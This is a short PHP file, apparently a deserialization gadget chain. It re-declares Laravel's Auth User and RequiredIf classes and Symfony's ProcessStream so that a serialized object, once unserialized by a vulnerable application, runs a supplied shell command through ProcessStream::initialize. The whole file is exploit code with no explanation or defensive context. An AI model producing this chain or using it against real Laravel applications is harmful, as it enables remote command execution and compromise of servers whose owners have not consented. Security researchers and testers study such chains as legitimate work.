<?php

namespace Illuminate\Foundation\Auth
{
    class User
    {
        protected $casts;

        public function __construct($command)
        {
            $this->casts = [[new \Illuminate\Validation\Rules\RequiredIf($command), 'x']];
        }
    }
}

namespace Illuminate\Validation\Rules
{
    class RequiredIf
    {
        public $condition;

        public function __construct($command)
        {
            $this->condition = [
                new \Symfony\Component\Mailer\Transport\Smtp\Stream\ProcessStream($command),
                'initialize'
            ];
        }
    }
}

namespace Symfony\Component\Mailer\Transport\Smtp\Stream
{
    class ProcessStream
    {
        private $command;

        public function __construct($command)
        {
            $this->command = $command;
        }
    }
}
